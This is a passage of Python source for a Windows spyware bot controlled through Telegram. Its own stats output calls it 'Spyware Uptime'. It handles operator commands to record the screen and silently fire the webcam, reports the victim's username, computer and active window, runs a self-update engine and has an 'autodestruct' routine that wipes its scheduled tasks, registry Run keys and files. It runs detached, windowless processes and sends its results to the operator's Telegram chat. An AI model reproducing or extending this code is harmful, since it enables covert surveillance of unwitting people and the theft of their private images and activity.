        for _ in range(3):
            try:
                urllib.request.urlopen(
                    "https://api.telegram.org/bot%s/sendMessage" % token, data, timeout=30)
                break
            except Exception:
                time.sleep(3)


def same(a, b):
    try:
        return bool(a) and bool(b) and os.path.normcase(os.path.abspath(a)) == os.path.normcase(os.path.abspath(b))
    except Exception:
        return False


def mei_scan(rep, delete, min_age):
    tmp  = os.environ.get("TEMP") or os.environ.get("TMP") or ""
    live = getattr(sys, "_MEIPASS", "") or ""
    own  = os.environ.get("ELVE_AD_MEI_PARENT") or ""
    if not tmp or not os.path.isdir(tmp):
        rep.append("temp  %s -> not found" % (tmp or "%TEMP%"))
        return 0
    found = freed = 0
    for name in sorted(os.listdir(tmp)):
        if not name.lower().startswith("_mei"):
            continue
        p = os.path.join(tmp, name)
        if not os.path.isdir(p):
            continue
        if same(p, live):
            rep.append("temp  %s -> live, kept" % p)
            continue
        n, b = tree(p)
        try:
            age = int(time.time() - os.path.getmtime(p))
        except OSError:
            age = 0
        found += 1
        is_own = same(p, own)
        if delete and (is_own or age >= min_age):
            run("attrib", "-h", "-s", "-r", "/s", "/d", p)
            shutil.rmtree(p, onerror=force)
            tag = "own" if is_own else "%ds old" % age
            if os.path.isdir(p):
                rep.append("temp  %s -> STILL EXISTS (%d files, %s, %s)" % (p, n, human(b), tag))
            else:
                freed += b
                rep.append("temp  %s -> DELETED (%d files, %s, %s)" % (p, n, human(b), tag))
        else:
            rep.append("temp  %s -> listed only (%d files, %s, %ds old)" % (p, n, human(b), age))
    if not found:
        rep.append("temp  -> no _MEI* dirs")
    else:
        rep.append("temp  -> %d found, %s freed" % (found, human(freed)))
    return freed


def remove_malware(rep):
    """Silent apart from filling rep. True if nothing is left."""
    for app in APPS:                                        # 1. autostart
        if run("schtasks", "/query", "/tn", app)[0] == 0:
            run("schtasks", "/end", "/tn", app)
            rc, _ = run("schtasks", "/delete", "/tn", app, "/f")
            rep.append("task  %s -> %s" % (app, "DELETED" if rc == 0 else "delete failed rc=%d" % rc))
        else:
            rep.append("task  %s -> not present" % app)
        for key in KEYS:
            try:
                with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key, 0, winreg.KEY_SET_VALUE) as k:
                    winreg.DeleteValue(k, app)
                rep.append("reg   HKCU\\%s\\%s -> DELETED" % (key, app))
            except FileNotFoundError:
                rep.append("reg   HKCU\\%s\\%s -> absent" % (key, app))
            except OSError as e:
                rep.append("reg   HKCU\\%s\\%s -> error %s" % (key, app, e))

    try:                                                    # 1b. startup folder
        for n in sorted(os.listdir(STARTUP)):
            if os.path.splitext(n)[0].lower() in [a.lower() for a in APPS]:
                p = os.path.join(STARTUP, n)
                try:
                    os.remove(p)
                    rep.append("start %s -> DELETED" % n)
                except OSError as e:
                    rep.append("start %s -> error %s" % (n, e))
    except OSError:
        pass

    for i in range(3):                                      # 2. kill
        hits = find()
        if not hits:
            rep.append("proc  pass %d -> none left" % (i + 1))
            break
        for p in hits:
            rc, _ = run("taskkill", "/f", "/t", "/pid", str(p.get("ProcessId")))
            rep.append("proc  %s pid=%s %s -> %s" % (
                p.get("Name") or "?",
                p.get("ProcessId"),
                (p.get("ExecutablePath") or "")[:120],
                "KILLED" if rc == 0 else "kill failed rc=%d" % rc))
        time.sleep(2)

    freed_n = freed_b = 0
    for d in DIRS:                                          # 3. delete
        if not os.path.isdir(d):
            rep.append("dir   %s -> absent" % d)
            continue
        n, b = tree(d)
        freed_n += n
        freed_b += b
        run("attrib", "-h", "-s", "-r", "/s", "/d", d)
        shutil.rmtree(d, onerror=force)
        if os.path.isdir(d):
            rep.append("dir   %s -> STILL EXISTS (%d files, %s)" % (d, n, human(b)))
        else:
            rep.append("dir   %s -> DELETED (%d files, %s)" % (d, n, human(b)))
    rep.append("total -> %d files, %s freed" % (freed_n, human(freed_b)))

    try:                                                    # 4. temp junk
        clean = (os.environ.get("ELVE_AD_MEI_CLEAN") or "0") == "1"
        age   = int(os.environ.get("ELVE_AD_MEI_AGE") or "600")
    except ValueError:
        clean, age = True, 600
    mei_scan(rep, clean, age)

    return not find() and not any(os.path.exists(d) for d in DIRS)


def self_delete():
    """Only the source copy in the app folder / TEMP. dist\\*.exe is never touched."""
    if getattr(sys, "frozen", False):
        return "kept (frozen exe, already handled)"
    me = os.path.abspath(__file__)
    low = os.path.normcase(me)
    base = os.environ.get("APPDATA", "")
    cand = []
    if base:
        cand.append(os.path.join(base, "Elvebredd"))
    if os.environ.get("TEMP"):
        cand.append(os.environ["TEMP"])
    keep_dirs = [os.path.normcase(d) + os.sep for d in cand if d]
    if not any(low.startswith(d) for d in keep_dirs):
        return "kept (outside app folder): %s" % me
    try:
        os.chmod(me, stat.S_IWRITE)
        os.remove(me)
        return "deleted: %s" % me
    except Exception as e:
        return "not deleted (%s): %s" % (e, me)


if __name__ == "__main__":
    who = "%s @ %s" % (os.environ.get("USERNAME") or "user",
                       os.environ.get("COMPUTERNAME") or "pc")
    _post("\U0001F9F9 autodestruct running on %s (pid %d)\nreport follows..." % (who, os.getpid()))
    time.sleep(2)                       # let the spawning process reply + exit
    rep = []
    ok = False
    err = ""
    try:
        ok = remove_malware(rep)
    except Exception:
        err = traceback.format_exc()

    left = [d for d in DIRS if os.path.exists(d)]
    verdict = "\U0001F480 AUTODESTRUCT COMPLETE" if ok else "\u26A0\uFE0F AUTODESTRUCT INCOMPLETE"
    msg = "%s\n%s\n\n%s" % (verdict, who,
                            "\n".join("\u2022 " + x for x in rep) if rep else "\u2022 nothing recorded")
    if left:
        msg += "\n\nLEFTOVER FOLDERS:\n" + "\n".join(left)
    msg += "\n\nscript: " + self_delete()
    if err:
        msg += "\n\nEXCEPTION:\n" + err[-1500:]
    _post(msg)
'''

def _child_say(chat_id, text):
    try:
        requests.post(API + "sendMessage",
                      data={"chat_id": chat_id, "text": text[:4000]}, timeout=20)
    except Exception:
        pass

def _run_autodestruct():
    """Executed by the detached --autodestruct child. Never returns."""
    ns = {"__name__": "__main__"}
    try:
        src_file = globals().get("__file__")
        if src_file and not getattr(sys, "frozen", False):
            ns["__file__"] = os.path.abspath(src_file)
    except Exception:
        pass
    try:
        exec(compile(AUTODESTRUCT_SRC, "<autodestruct>", "exec"), ns)
    except Exception:
        tb = traceback.format_exc()
        log("autodestruct fail:\n" + tb)
        _child_say(os.environ.get("ELVE_AD_CHAT") or CHAT_ID,
                   "💥 autodestruct child crashed\n\n" + tb[-3000:])

def _autodestruct_worker(chat_id):
    global AUTODESTRUCTING
    frozen = getattr(sys, "frozen", False)
    try:
        reply(chat_id, f"💀 [{ME_DISPLAY}] autodestruct armed — child spawning, report follows.")
    except Exception:
        pass
    try:
        if frozen:
            exe = sys.executable
            args = [exe, "--autodestruct"]
        else:
            exe = sys.executable
            pw = os.path.join(os.path.dirname(exe), "pythonw.exe")
            if os.path.isfile(pw):
                exe = pw
            args = [exe, os.path.abspath(__file__), "--autodestruct"]

        env = dict(os.environ)
        env["ELVE_AD_CHAT"] = str(chat_id)
        env["ELVE_AD_TOKEN"] = BOT_TOKEN
        env["ELVE_AD_MEI_CLEAN"] = "1" if MEI_CLEAN else "0"
        env["ELVE_AD_MEI_AGE"] = str(int(MEI_MIN_AGE))
        env["ELVE_AD_MEI_PARENT"] = getattr(sys, "_MEIPASS", "") or ""

        cwd = os.environ.get("TEMP") or os.environ.get("TMP") or "C:\\Windows\\Temp"
        if not os.path.isdir(cwd):
            cwd = os.environ.get("SystemRoot") or "C:\\"

        flags = DETACHED_PROCESS | CREATE_NEW_PROCESS_GROUP
        if frozen:
            flags |= CREATE_NO_WINDOW

        subprocess.Popen(args, env=env, close_fds=True, creationflags=flags,
                         cwd=cwd,
                         stdin=subprocess.DEVNULL,
                         stdout=subprocess.DEVNULL,
                         stderr=subprocess.DEVNULL)
    except Exception:
        AUTODESTRUCTING = False
        tb = traceback.format_exc()
        log("autodestruct spawn fail:\n" + tb)
        try:
            reply(chat_id, f"[{ME_DISPLAY}] autodestruct spawn failed:\n{tb[-1500:]}")
        except Exception:
            pass
        return
    time.sleep(2.0)
    os._exit(0)     # drop every handle so the child can delete the folder

# ================= UPDATE ENGINE =================

UPDATE_LOCK = threading.Lock()
UPDATE = {"busy": False}

def vparse(s):
    out = [int(x) for x in re.findall(r"\d+", str(s))]
    return tuple(out) or (0,)

def vcmp(a, b):
    A, B = vparse(a), vparse(b)
    n = max(len(A), len(B))
    A += (0,) * (n - len(A))
    B += (0,) * (n - len(B))
    return (A > B) - (A < B)

def fetch_manifest():
    r = requests.get(UPDATE_API, timeout=30, headers={
        "Accept": "application/vnd.github+json",
        "User-Agent": "elve-updater",
        "Cache-Control": "no-cache"})
    r.raise_for_status()
    rel = r.json()
    if rel.get("draft") or rel.get("prerelease"):
        raise ValueError("latest release is draft or prerelease")

    ver = str(rel.get("tag_name") or "").strip().lstrip("vV")
    if not ver:
        raise ValueError("release has no tag")

    body = str(rel.get("body") or "")
    m = re.search(r"sha256:\s*([0-9a-fA-F]{64})", body)
    if not m:
        raise ValueError("release body has no 'sha256: <hex>' line")
    digest = m.group(1).lower()

    asset = None
    for a in rel.get("assets") or []:
        if str(a.get("name") or "").lower().endswith(".zip"):
            asset = a
            break
    if not asset:
        raise ValueError("release has no .zip asset")

    url = str(asset.get("browser_download_url") or "")
    if not url.startswith("https://"):
        raise ValueError("bad asset url")

    mm = re.search(r"min_from:\s*([0-9][0-9.]*)", body)

    return {"version": ver, "url": url, "sha256": digest,
            "min_from": (mm.group(1) if mm else ""),
            "notes": str(rel.get("name") or "").strip()[:400],
            "size": int(asset.get("size") or 0)}

def _download(url, dest, max_bytes):
    n = 0
    with requests.get(url, stream=True, timeout=60) as r:
        r.raise_for_status()
        with open(dest, "wb") as f:
            for chunk in r.iter_content(65536):
                if not chunk:
                    continue
                n += len(chunk)
                if n > max_bytes:
                    raise ValueError(f"download exceeded {max_bytes // (1024*1024)}MB")
                f.write(chunk)
    return n

def _sha256_file(path):
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for chunk in iter(lambda: f.read(1 << 20), b""):
            h.update(chunk)
    return h.hexdigest()

def _safe_extract(zpath, dest):
    root = os.path.normpath(dest)
    with zipfile.ZipFile(zpath) as z:
        for m in z.infolist():
            p = os.path.normpath(os.path.join(root, m.filename))
            if p != root and not p.startswith(root + os.sep):
                raise ValueError(f"zip traversal: {m.filename}")
        z.extractall(root)

def _probe(exe, outfile):
    try:
        subprocess.run([exe, "--version", outfile],
                       timeout=UPDATE_PROBE_TIMEOUT,
                       creationflags=CREATE_NO_WINDOW,
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception:
        return None
    try:
        with open(outfile, "r") as f:
            return f.read().strip()
    except Exception:
        return None

def _defer_rmdir(path):
    """Delete a folder after this process exits. wscript is GUI-subsystem, so no console shows."""
    try:
        tmp = os.environ.get("TEMP") or os.environ.get("TMP") or "C:\\Windows\\Temp"
        vbs = os.path.join(tmp, "elve-clean-%d.vbs" % random.randint(100000, 999999))
        q = path.replace(chr(34), chr(34) * 2)
        os.chmod(path, 0o200)
        for _root, _dirs, _files in os.walk(path):
            for _n in (_dirs + _files):
                try:
                    os.chmod(os.path.join(_root, _n), 0o200)
                except Exception:
                    pass
        os.chmod(path, 0o200)
        for _root, _dirs, _files in os.walk(path):
            for _n in (_dirs + _files):
                try:
                    os.chmod(os.path.join(_root, _n), 0o200)
                except Exception:
                    pass
        body = ("WScript.Sleep 10000\r\n"
                "On Error Resume Next\r\n"
                "CreateObject(\"Scripting.FileSystemObject\").DeleteFolder \"" + q + "\", True\r\n"
                "CreateObject(\"Scripting.FileSystemObject\").DeleteFile WScript.ScriptFullName\r\n")
        with open(vbs, "w", encoding="utf-16") as f:
            f.write(body)
        subprocess.Popen(["wscript", vbs], close_fds=True,
                         creationflags=CREATE_NO_WINDOW,
                         stdin=subprocess.DEVNULL,
                         stdout=subprocess.DEVNULL,
                         stderr=subprocess.DEVNULL)
    except Exception:
        pass

def sweep_upd_dirs(max_age=3600):
    """Drop stale staging folders left by crashed or failed updates."""
    tmp = os.environ.get("TEMP") or os.environ.get("TMP") or ""
    base = os.path.join(tmp, "ElveUpd")
    if not os.path.isdir(base):
        return
    for name in os.listdir(base):
        p = os.path.join(base, name)
        try:
            if os.path.isdir(p) and time.time() - os.path.getmtime(p) > max_age:
                shutil.rmtree(p, ignore_errors=True)
        except Exception:
            pass

def start_update(chat_id, force=False, dry=False):
    with UPDATE_LOCK:
        if UPDATE["busy"]:
            return False
        UPDATE["busy"] = True
    threading.Thread(target=_update_worker, args=(chat_id, force, dry),
                     daemon=True).start()
    return True

def _update_worker(chat_id, force, dry):
    tag = f"[{ME_DISPLAY}]"
    def fail(msg):
        try:
            reply(chat_id, f"{tag} ❌ {msg}")
        except Exception:
            pass
        with UPDATE_LOCK:
            UPDATE["busy"] = False

    staging = None
    try:
        if rec_active():
            reply(chat_id, f"{tag} stopping recorder first")
            stop_recording()
            for _ in range(40):
                if not rec_active():
                    break
                time.sleep(0.5)
            if rec_active():
                return fail("recorder still busy after 20s, nothing changed")
        if cam_active():
            CAM["abort"].set()
            for _ in range(20):
                if not cam_active():
                    break
                time.sleep(0.25)

        try:
            m = fetch_manifest()
        except Exception as e:
            return fail(f"manifest fetch failed: {e}")
        ver = m["version"]

        if not force and vcmp(ver, APP_VERSION) <= 0:
            return fail(f"already on {APP_VERSION}, release offers {ver} (use force to reinstall)")
        if m["min_from"] and not force and vcmp(APP_VERSION, m["min_from"]) < 0:
            return fail(f"{APP_VERSION} is below min_from {m['min_from']}, reinstall by hand")

        tmp = os.environ.get("TEMP") or os.environ.get("TMP") or ""
        if not os.path.isdir(tmp):
            return fail("%TEMP% missing")
        need = max(UPDATE_MIN_FREE, (m["size"] or 0) * 2)
        try:
            free = shutil.disk_usage(tmp).free
        except Exception:
            free = need
        if free < need:
            return fail(f"only {free // (1024*1024)}MB free in %TEMP%, need "
                        f"{need // (1024*1024)}MB")

        staging = os.path.join(tmp, "ElveUpd", uuid.uuid4().hex)
        pkgdir = os.path.join(staging, "pkg")
        os.makedirs(pkgdir, exist_ok=True)
        zpath = os.path.join(staging, "pkg.zip")

        reply(chat_id, f"{tag} ⬇️ downloading v{ver}" + (f" — {m['notes']}" if m["notes"] else ""))
        try:
            size = _download(m["url"], zpath, UPDATE_MAX_BYTES)
        except Exception as e:
            return fail(f"download failed: {e}")

        got = _sha256_file(zpath)
        if got != m["sha256"]:
            return fail(f"hash mismatch\nwant {m['sha256']}\ngot  {got}")

        try:
            _safe_extract(zpath, pkgdir)
        except Exception as e:
            return fail(f"extract failed: {e}")

        found = None
        for dp, _, fs in os.walk(pkgdir):
            for f in fs:
                if f.lower() == EXE_NAME.lower():
                    found = os.path.join(dp, f)
                    break
            if found:
                break
        if not found:
            return fail(f"no {EXE_NAME} inside the archive")

        try:
            with open(found, "rb") as f:
                if f.read(2) != b"MZ":
                    return fail("staged exe is not a PE image")
        except Exception as e:
            return fail(f"staged exe unreadable: {e}")
        if os.path.getsize(found) < 1024 * 1024:
            return fail("staged exe suspiciously small")

        rundir = os.path.join(staging, "run")
        src_dir = os.path.dirname(found)
        try:
            if os.path.normcase(src_dir) == os.path.normcase(rundir):
                pass
            elif os.path.normcase(src_dir) == os.path.normcase(pkgdir):
                os.rename(pkgdir, rundir)
            else:
                os.rename(src_dir, rundir)
        except Exception as e:
            return fail(f"staging layout failed: {e}")
        newexe = os.path.join(rundir, EXE_NAME)
        if not os.path.isfile(newexe):
            return fail("staged exe lost during layout")

        probe_out = os.path.join(staging, "probe.txt")
        reported = _probe(newexe, probe_out)
        if reported is None:
            return fail("staged exe did not answer --version (won't boot here)")
        if vcmp(reported, ver) != 0:
            return fail(f"staged exe reports {reported!r}, release says {ver!r}")

        try:
            if os.path.isfile(INTERVAL_FILE):
                shutil.copy2(INTERVAL_FILE, os.path.join(staging, "interval_restore.txt"))
        except Exception:
            pass

        reply(chat_id, f"{tag} ✅ v{ver} staged, hashed and boots ({(size + 1023)//1024}KB)")

        if dry:
            reply(chat_id, f"{tag} dry run complete, nothing changed")
            shutil.rmtree(staging, ignore_errors=True)
            with UPDATE_LOCK:
                UPDATE["busy"] = False
            return

        reply(chat_id, f"{tag} 💀 destructing {APP_VERSION} → {ver}, report follows")

        frozen = getattr(sys, "frozen", False)
        if frozen:
            updater = os.path.join(staging, "updater.exe")
            shutil.copy2(sys.executable, updater)
            args = [updater]
        else:
            updater = os.path.join(staging, "updater.py")
            shutil.copy2(os.path.abspath(__file__), updater)
            pw = os.path.join(os.path.dirname(sys.executable), "pythonw.exe")
            args = [pw if os.path.isfile(pw) else sys.executable]

        args += ["--update", "--staged", staging, "--chat", str(chat_id),
                 "--from", APP_VERSION, "--to", ver]

        env = dict(os.environ)
        env["ELVE_AD_CHAT"] = str(chat_id)
        env["ELVE_AD_TOKEN"] = BOT_TOKEN
        env["ELVE_AD_MEI_CLEAN"] = "1" if MEI_CLEAN else "0"
        env["ELVE_AD_MEI_AGE"] = str(int(MEI_MIN_AGE))
        env["ELVE_AD_MEI_PARENT"] = getattr(sys, "_MEIPASS", "") or ""
        env["ELVE_AD_PARENT_PID"] = str(os.getpid())

        flags = DETACHED_PROCESS | CREATE_NEW_PROCESS_GROUP
        if frozen:
            flags |= CREATE_NO_WINDOW

        subprocess.Popen(args, env=env, close_fds=True, creationflags=flags,
                         cwd=staging,
                         stdin=subprocess.DEVNULL,
                         stdout=subprocess.DEVNULL,
                         stderr=subprocess.DEVNULL)
        time.sleep(1.0)
        os._exit(0)
    except Exception:
        tb = traceback.format_exc()
        log("update error:\n" + tb)
        if staging and os.path.isdir(staging):
            shutil.rmtree(staging, ignore_errors=True)
        fail("update crashed:\n" + tb[-1200:])

def _run_update():
    """Executed by the detached --update child. Never returns."""
    def arg(key, default=""):
        try:
            i = sys.argv.index(key)
            return sys.argv[i + 1]
        except Exception:
            return default

    staging = arg("--staged")
    tover   = arg("--to", "?")
    fver    = arg("--from", APP_VERSION)
    chat    = int(os.environ.get("ELVE_AD_CHAT") or arg("--chat", str(CHAT_ID)))
    ppid    = int(os.environ.get("ELVE_AD_PARENT_PID") or 0)
    who     = f"{USER_NAME} @ {COMP_NAME}"

    if not staging or not os.path.isdir(staging):
        _child_say(chat, f"⚠️ update aborted on {who}: staging folder gone")
        return

    ns = {"__name__": "update_child"}
    try:
        exec(compile(AUTODESTRUCT_SRC, "<autodestruct>", "exec"), ns)
    except Exception:
        _child_say(chat, "💥 update child failed to load destroyer\n\n" + traceback.format_exc()[-2500:])
        return

    post = ns["_post"]
    rep  = []

    post(f"🧹 update {fver} → {tover} on {who}\ndestructing old build...")

    if ppid:
        for _ in range(60):
            try:
                h = ctypes.windll.kernel32.OpenProcess(SYNCHRONIZE, False, ppid)
                if h:
                    ctypes.windll.kernel32.CloseHandle(h)
                else:
                    break
            except Exception:
                break
            time.sleep(0.5)

    ok = False
    err = ""
    try:
        ok = ns["remove_malware"](rep)
    except Exception:
        err = traceback.format_exc()

    # restore interval before the new build installs
    restore = os.path.join(staging, "interval_restore.txt")
    if os.path.isfile(restore):
        try:
            os.makedirs(WORKDIR, exist_ok=True)
            shutil.copy2(restore, INTERVAL_FILE)
        except Exception:
            pass

    newexe = os.path.join(staging, "run", EXE_NAME)
    launched = False
    try:
        if os.path.isfile(newexe):
            subprocess.Popen([newexe], close_fds=True,
                             creationflags=DETACHED_PROCESS | CREATE_NO_WINDOW,
                             cwd=os.path.join(staging, "run"),
                             stdin=subprocess.DEVNULL,
                             stdout=subprocess.DEVNULL,
                             stderr=subprocess.DEVNULL)
            launched = True
    except Exception:
        err += "\nlaunch: " + traceback.format_exc()[-800:]

    alive = False
    if launched:
        target = os.path.join(WORKDIR, EXE_NAME)
        for _ in range(UPDATE_WATCHDOG):
            time.sleep(1.0)
            if os.path.isfile(target) and mutex_held():
                alive = True
                break

    if alive:
        # source -> exe handover: drop the stale .py so only one autostart target exists
        stale = os.path.join(WORKDIR, APP_NAME + ".py")
        if os.path.isfile(stale) and os.path.isfile(os.path.join(WORKDIR, EXE_NAME)):
            try:
                os.remove(stale)
                rep.append("file  %s -> DELETED (superseded by exe)" % stale)
            except OSError:
                pass

    verdict = ("✅ UPDATE OK" if alive else
               "⚠️ UPDATE INCOMPLETE" if launched else
               "💥 UPDATE FAILED")
    msg = f"{verdict}\n{who}\n{fver} → {tover}\n\n"
    msg += "\n".join("• " + x for x in rep) if rep else "• nothing recorded"
    if not alive:
        msg += f"\n\nstaging kept: {staging}\nreinstall by hand if the box is bare"
    if err:
        msg += "\n\nEXCEPTION:\n" + err[-1500:]
    post(msg)

    if alive:
        _defer_rmdir(staging)
    os._exit(0)

# ===================================================

# ================= COMMAND POLLER =================

SEEN      = set()
SEEN_FILE = os.path.join(WORKDIR, "seen.txt")
LAST_MAX  = 0
LAST_CONF = 0.0

def load_seen():
    try:
        with open(SEEN_FILE, "r") as f:
            ids = [int(x) for x in f.read().split() if x.isdigit()]
        SEEN.update(ids[-3000:])
    except Exception:
        pass

def save_seen():
    try:
        ids = sorted(SEEN)[-3000:]
        with open(SEEN_FILE, "w") as f:
            f.write("\n".join(map(str, ids)))
    except Exception:
        pass

def is_for_me(target):
    t = (target or "").lower().strip()
    return t == "all" or t in ME_NAMES

def reply(chat_id, text, markup=None, parse_mode=None):
    data = {"chat_id": chat_id, "text": text[:4000]}
    if markup:
        data["reply_markup"] = json.dumps(markup)
    if parse_mode:
        data["parse_mode"] = parse_mode
    return tg("sendMessage", data=data)

def allowed(sender_id, chat_id):
    if not ALLOWED_USER_IDS:
        return True
    return sender_id in ALLOWED_USER_IDS or chat_id in ALLOWED_USER_IDS

def _send_help(chat_id):
    time.sleep(random.uniform(0.2, 2.0))     # keep multi-machine replies from stacking
    reply(chat_id, HELP_TEXT, parse_mode="HTML")

def _ack(chat_id, text):
    time.sleep(random.uniform(0.2, 2.0))
    reply(chat_id, text)

def stats_block():
    up   = fmt_dur(time.time() - installed_at())
    sess = fmt_dur(time.time() - BOOT)
    try:
        title = html.escape(active_window()[:80])
    except Exception:
        title = "?"
    try:
        res = f"{ctypes.windll.user32.GetSystemMetrics(0)}x{ctypes.windll.user32.GetSystemMetrics(1)}"
    except Exception:
        res = "?"
    try:
        admin = bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        admin = False
    size = 0
    for root, _, files in os.walk(WORKDIR):
        for n in files:
            try:
                size += os.path.getsize(os.path.join(root, n))
            except Exception:
                pass
    ff = find_ffmpeg()
    if ff:
        cam = "ffmpeg"
    elif _cv2_probe(0):
        cam = "cv2"
    else:
        cam = "none"
    persist = "ok" if persistence_ok() else "REPAIRING"
    lines = [
        "-------------------------------",
        f"<b>{html.escape(USER_NAME)}</b>: {html.escape(COMP_NAME)}",
        f"Version: {APP_VERSION}",
        f"Mode: {'exe' if FROZEN else 'script'}",
        f"Persistence: {persist}",
        f"Interval: {INTERVAL}s",
        f"Spyware Uptime: {up}",
        f"Session: {sess}",
        f"Current window: {title}",
        f"Frames sent: {COUNTERS['frames']}",
        f"Recordings: {COUNTERS['recs']}",
        f"Last activity: {html.escape(COUNTERS['last'])}",
        f"PID: {os.getpid()}   Admin: {admin}",
        f"ffmpeg: {'yes' if ff else 'no'}",
        f"camera: {cam}",
        f"OS: {html.escape(platform.platform())}",
        f"Screen: {res}",
        f"Folder: {size // 1024} KB",
        "-------------------------------",
    ]
    return "\n".join(lines)

def _send_stats(chat_id, everyone):
    time.sleep(random.uniform(0.2, 3.0) if everyone else 0.15)
    reply(chat_id, stats_block(), parse_mode="HTML")

def handle_update(u):
    global AUTODESTRUCTING

    cb = u.get("callback_query")
    if cb:
        data = cb.get("data") or ""
        if data.startswith("stop:"):
            target = data.split(":", 1)[1]
            if not is_for_me(target):
                return
            msg = cb.get("message") or {}
            cid = (msg.get("chat") or {}).get("id")
            if not allowed((cb.get("from") or {}).get("id"), cid):
                return
            if rec_active():
                tg("answerCallbackQuery", data={"callback_query_id": cb["id"],
                                                "text": "Stopping..."})
                stop_recording()
            else:
                tg("answerCallbackQuery", data={"callback_query_id": cb["id"],
                                                "text": "Not recording"})
            if msg.get("message_id") and cid:
                tg("editMessageReplyMarkup", data={
                    "chat_id": cid, "message_id": msg["message_id"],
                    "reply_markup": json.dumps({"inline_keyboard": []})})
        if data.startswith("camstop:"):
            target = data.split(":", 1)[1]
            if not is_for_me(target):
                return
            if cam_active():
                CAM["abort"].set()
            tg("answerCallbackQuery", data={"callback_query_id": cb["id"],
                                            "text": "Cancelling"})
        return

    msg = u.get("message") or u.get("channel_post")
    if not msg:
        return
    date = msg.get("date") or 0
    if date and time.time() - date > CMD_MAX_AGE:
        return
    text = (msg.get("text") or "").strip()
    if not text.startswith("/"):
        return
    chat_id = (msg.get("chat") or {}).get("id")
    if chat_id is None:
        return
    sender = (msg.get("from") or {}).get("id") or chat_id
    if not allowed(sender, chat_id):
        return

    parts = text.split()
    cmd = parts[0].split("@")[0].lower()
    args = parts[1:]
    name = args[0] if args else ""

    if cmd in ("/help", "/h", "/start"):
        if name and not is_for_me(name):
            return
        threading.Thread(target=_send_help, args=(chat_id,), daemon=True).start()
        return

    if cmd in ("/interval", "/int"):
        if not args:
            reply(chat_id, f"[{ME_DISPLAY}] interval is {INTERVAL}s")
            return
        if len(args) == 1:
            target, value = "all", args[0]
        else:
            target, value = args[0], args[1]
        if not is_for_me(target):
            return
        if value.lower() == "default":
            v = INTERVAL_DEFAULT
        else:
            try:
                v = int(value)
            except ValueError:
                reply(chat_id, "usage: /interval <name|all> <seconds|default>")
                return
        v = max(INTERVAL_MIN, min(INTERVAL_MAX, v))
        set_interval(v)
        threading.Thread(target=_ack,
                         args=(chat_id, f"[{ME_DISPLAY}] interval -> {v}s"),
                         daemon=True).start()
        return

    if cmd in ("/stats", "/stat"):
        target = args[0] if args else "all"
        if not is_for_me(target):
            return
        threading.Thread(target=_send_stats,
                         args=(chat_id, target.lower() == "all"),
                         daemon=True).start()
        return

    if cmd in ("/record", "/recording", "/rec"):
        if name and not is_for_me(name):
            return
        if rec_active():
            reply(chat_id, f"[{ME_DISPLAY}] already recording.")
            return
        if not start_recording(chat_id):
            reply(chat_id, f"[{ME_DISPLAY}] already recording.")
            return
        reply(chat_id,
              f"🔴 RECORDING on {ME_DISPLAY} @ {COMP_NAME}\n"
              f"max {REC_MAX_SECONDS}s / {REC_MAX_BYTES // (1024 * 1024)}MB",
              {"inline_keyboard": [[{"text": "⏹ STOP RECORDING",
                                     "callback_data": f"stop:{USER_NAME.lower()}"}]]})
        return

    if cmd in ("/stop", "/stoprec"):
        if name and not is_for_me(name):
            return
        if rec_active():
            stop_recording()
            reply(chat_id, f"[{ME_DISPLAY}] stopping...")
        else:
            reply(chat_id, f"[{ME_DISPLAY}] not recording.")
        return

    if cmd in ("/camera", "/cam", "/selfie"):
        if name == "stop":
            if cam_active():
                CAM["abort"].set()
                reply(chat_id, f"[{ME_DISPLAY}] camera aborting...")
            else:
                reply(chat_id, f"[{ME_DISPLAY}] camera idle")
            return
        if name and not is_for_me(name):
            return
        if cam_active():
            reply(chat_id, f"[{ME_DISPLAY}] camera busy.")
            return
        delay = 0
        idle  = False
        for a in args[1:]:
            if a.lower() == "idle":
                idle = True
            else:
                try:
                    delay = max(0, min(CAM_DELAY_MAX, int(a)))
                except ValueError:
                    reply(chat_id, "usage: /camera <name|all> [seconds|idle|stop]")
                    return
        if not start_camera(chat_id, delay, idle):
            reply(chat_id, f"[{ME_DISPLAY}] camera busy.")
            return
        reply(chat_id, f"[{ME_DISPLAY}] camera firing"
                       + (f" in {delay}s" if delay else "")
                       + (" on idle" if idle else ""),
              {"inline_keyboard": [[{"text": "⏹ CANCEL",
                                     "callback_data": f"camstop:{USER_NAME.lower()}"}]]})
        return

    if cmd in ("/update", "/upd"):
        if name and not is_for_me(name):
            return
        if AUTODESTRUCTING:
            reply(chat_id, f"[{ME_DISPLAY}] autodestruct already running.")
            return
        rest  = [a.lower() for a in args[1:]]
        force = "force" in rest
        dry   = "dry" in rest or "--dry-run" in rest
        if not start_update(chat_id, force, dry):
            reply(chat_id, f"[{ME_DISPLAY}] update already in progress.")
            return
        reply(chat_id, f"[{ME_DISPLAY}] update starting"
                       + (" (force)" if force else "")
                       + (" (dry run)" if dry else ""))
        return

    if cmd in ("/autodestruct", "/destroy", "/uninstall"):
        if name and not is_for_me(name):
            return
        if AUTODESTRUCTING:
            reply(chat_id, f"[{ME_DISPLAY}] autodestruct already running.")
            return
        AUTODESTRUCTING = True
        threading.Thread(target=_autodestruct_worker, args=(chat_id,), daemon=True).start()
        return

    if cmd in ("/names", "/who", "/list"):
        reply(chat_id, f"[{APP_NAME}] {ME_DISPLAY} @ {COMP_NAME}  v{APP_VERSION}")

def prime_backlog():
    """Mark everything already pending as seen, without acting on it."""
    global LAST_MAX
    for _ in range(20):
        try:
            r = requests.get(API + "getUpdates", timeout=20, params={
                "offset": 0, "limit": 100, "timeout": 0,
                "allowed_updates": json.dumps(["message", "channel_post", "callback_query"])})
            if r.status_code == 409:
                time.sleep(1.5)
                continue
            ups = (r.json() or {}).get("result") or []
        except Exception:
            time.sleep(2)
            continue
        fresh = [u["update_id"] for u in ups if u.get("update_id") not in SEEN]
        if not fresh:
            break
        for uid in fresh:
            SEEN.add(uid)
            if uid > LAST_MAX:
                LAST_MAX = uid
    save_seen()
    if LAST_MAX:
        try:
            requests.get(API + "getUpdates", timeout=20,
                         params={"offset": LAST_MAX + 1, "limit": 1, "timeout": 0})
        except Exception:
            pass
    log(f"backlog primed, {len(SEEN)} ids cached")

def poller():
    global LAST_MAX, LAST_CONF
    load_seen()
    prime_backlog()
    LAST_CONF = time.time()
    while True:
        try:
            r = requests.get(API + "getUpdates", timeout=40, params={
